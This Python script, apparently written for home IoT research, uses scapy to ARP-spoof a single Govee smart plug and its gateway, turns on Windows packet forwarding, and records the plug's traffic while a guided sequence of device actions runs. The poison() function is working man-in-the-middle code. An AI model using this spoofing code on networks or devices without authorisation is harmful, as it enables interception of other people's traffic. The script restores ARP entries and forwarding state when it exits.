"""Time-boxed ARP man-in-the-middle capture of ONE device (the Govee plug).

Poisons only the plug <-> gateway ARP entries and lets the Windows kernel
forward the plug's traffic (IPv4 forwarding is enabled on the Wi-Fi interface
for the duration and restored afterwards), so the plug stays online while
every packet is recorded to a pcapng. ARP tables are restored on exit
(normal end, Ctrl+C, or error).

Must run elevated (Npcap admin-only mode, and changing interface forwarding).
    .venv\\Scripts\\python research\\wifi\\arp_mitm.py --minutes 15 --guided

Guided mode prints a timed sequence of actions to perform and logs them to
<capture>.markers.txt so the capture can be correlated with events.
"""

from __future__ import annotations

import argparse
import datetime as dt
import pathlib
import subprocess
import threading
import time

from scapy.all import (  # type: ignore[import-untyped]
    ARP,
    Ether,
    IP,
    PcapNgWriter,
    conf,
    get_if_hwaddr,
    getmacbyip,
    sendp,
    sniff,
)

PLUG_IP = "192.168.0.202"
PLUG_MAC = "d0:c9:07:a2:93:c0"
GATEWAY_IP = "192.168.0.1"

GUIDED_STEPS = [
    (0, "Baseline: do nothing (idle keepalive traffic)"),
    (90, "UNPLUG the smart plug from the wall, wait 10 s, plug it back in (boot sequence)"),
    (240, "Phone on WiFi: in Govee app turn plug OFF, wait 10 s, turn ON"),
    (300, "Phone: disable WiFi (cellular only). In app turn plug OFF, wait 10 s, ON. Re-enable WiFi after"),
    (390, "Press the PHYSICAL button on the plug twice, 10 s apart"),
    (450, "In app: create a schedule entry (e.g. ON at some future time), then edit it, then delete it"),
    (570, "In app: open device settings -> check for firmware update"),
    (660, "Idle until end (keepalive timing)"),
]


def _ps(cmd: str) -> str:
    return subprocess.run(
        ["powershell", "-NoProfile", "-Command", cmd], capture_output=True, text=True, check=True
    ).stdout.strip()


def get_forwarding(my_ip: str) -> tuple[int, str]:
    idx = int(_ps(f"(Get-NetIPAddress -IPAddress {my_ip}).InterfaceIndex"))
    state = _ps(f"(Get-NetIPInterface -InterfaceIndex {idx} -AddressFamily IPv4).Forwarding")
    return idx, state


def set_forwarding(idx: int, state: str) -> None:
    _ps(f"Set-NetIPInterface -InterfaceIndex {idx} -AddressFamily IPv4 -Forwarding {state}")


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--minutes", type=float, default=15)
    ap.add_argument("--guided", action="store_true")
    ap.add_argument("--out", default="research/data/captures")
    args = ap.parse_args()

    conf.verb = 0
    iface, my_ip, _ = conf.route.route(PLUG_IP)
    if "loopback" in str(iface).lower():
        raise SystemExit(
            "No route to the plug via a real adapter: Npcap driver is probably stopped.\n"
            "Fix (elevated):  sc.exe start npcap   (optionally: sc.exe config npcap start= auto)"
        )
    my_mac = get_if_hwaddr(iface)
    gw_mac = getmacbyip(GATEWAY_IP)
    if not gw_mac or gw_mac.lower() == "ff:ff:ff:ff:ff:ff" or my_mac == "00:00:00:00:00:00":
        raise SystemExit(f"bad MACs (me={my_mac} gw={gw_mac}); refusing to poison")
    if_idx, fwd_before = get_forwarding(my_ip)
    print(f"iface={iface} idx={if_idx} me={my_mac}/{my_ip} gw={gw_mac} plug={PLUG_MAC} forwarding={fwd_before}")

    out_dir = pathlib.Path(args.out)
    out_dir.mkdir(parents=True, exist_ok=True)
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    pcap_path = out_dir / f"plug-{stamp}.pcapng"
    markers_path = out_dir / f"plug-{stamp}.markers.txt"
    writer = PcapNgWriter(str(pcap_path))
    markers = markers_path.open("w", encoding="utf-8")
    write_lock = threading.Lock()

    def mark(text: str) -> None:
        line = f"{dt.datetime.now().isoformat(timespec='milliseconds')}  {text}"
        print(">>> " + line, flush=True)
        markers.write(line + "\n")
        markers.flush()

    stop = threading.Event()
    counts = {"from_plug": 0, "to_plug": 0}

    def poison() -> None:
        to_plug = Ether(dst=PLUG_MAC) / ARP(op=2, pdst=PLUG_IP, hwdst=PLUG_MAC, psrc=GATEWAY_IP, hwsrc=my_mac)
        to_gw = Ether(dst=gw_mac) / ARP(op=2, pdst=GATEWAY_IP, hwdst=gw_mac, psrc=PLUG_IP, hwsrc=my_mac)
        while not stop.is_set():
            sendp([to_plug, to_gw], iface=iface)
            stop.wait(2)

    def restore() -> None:
        fix_plug = Ether(dst=PLUG_MAC) / ARP(op=2, pdst=PLUG_IP, hwdst=PLUG_MAC, psrc=GATEWAY_IP, hwsrc=gw_mac)
        fix_gw = Ether(dst=gw_mac) / ARP(op=2, pdst=GATEWAY_IP, hwdst=gw_mac, psrc=PLUG_IP, hwsrc=PLUG_MAC)
        for _ in range(5):
            sendp([fix_plug, fix_gw], iface=iface)
            time.sleep(0.5)

    def handle(pkt) -> None:  # noqa: ANN001
        # Record only; the kernel does the forwarding. Our own forwarded copies
        # (src MAC = ours) are skipped so each packet appears once.
        if Ether not in pkt or pkt[Ether].src.lower() == my_mac.lower():
            return
        if pkt[Ether].src.lower() == PLUG_MAC:
            counts["from_plug"] += 1
        elif IP in pkt and pkt[IP].dst == PLUG_IP:
            counts["to_plug"] += 1
        with write_lock:
            writer.write(pkt)

    bpf = f"ether src {PLUG_MAC} or ether dst {PLUG_MAC} or (ether src {gw_mac} and dst host {PLUG_IP})"

    poisoner = threading.Thread(target=poison, daemon=True)
    sniffer = threading.Thread(
        target=lambda: sniff(iface=iface, filter=bpf, prn=handle, store=False, stop_filter=lambda _: stop.is_set()),
        daemon=True,
    )
    end = time.monotonic() + args.minutes * 60
    start = time.monotonic()
    try:
        if fwd_before != "Enabled":
            set_forwarding(if_idx, "Enabled")
        sniffer.start()
        time.sleep(1)  # let the capture start before redirecting traffic
        poisoner.start()
        mark(f"capture start -> {pcap_path}")
        steps = list(GUIDED_STEPS) if args.guided else []
        last_report = 0.0
        while time.monotonic() < end:
            elapsed = time.monotonic() - start
            while steps and elapsed >= steps[0][0]:
                mark("STEP: " + steps.pop(0)[1])
            if elapsed - last_report >= 30:
                print(f"  t+{elapsed:5.0f}s packets {counts}", flush=True)
                last_report = elapsed
            time.sleep(0.5)
    except KeyboardInterrupt:
        mark("interrupted")
    finally:
        stop.set()
        mark(f"capture end, packets {counts}; restoring ARP")
        restore()
        if fwd_before != "Enabled":
            set_forwarding(if_idx, fwd_before)
        with write_lock:
            writer.close()
        markers.close()
        print(f"ARP restored, forwarding back to {fwd_before}. Files:", pcap_path, markers_path)
        if counts["to_plug"] == 0:
            print("WARNING: no return traffic seen - router may ignore spoofed ARP.")


if __name__ == "__main__":
    main()
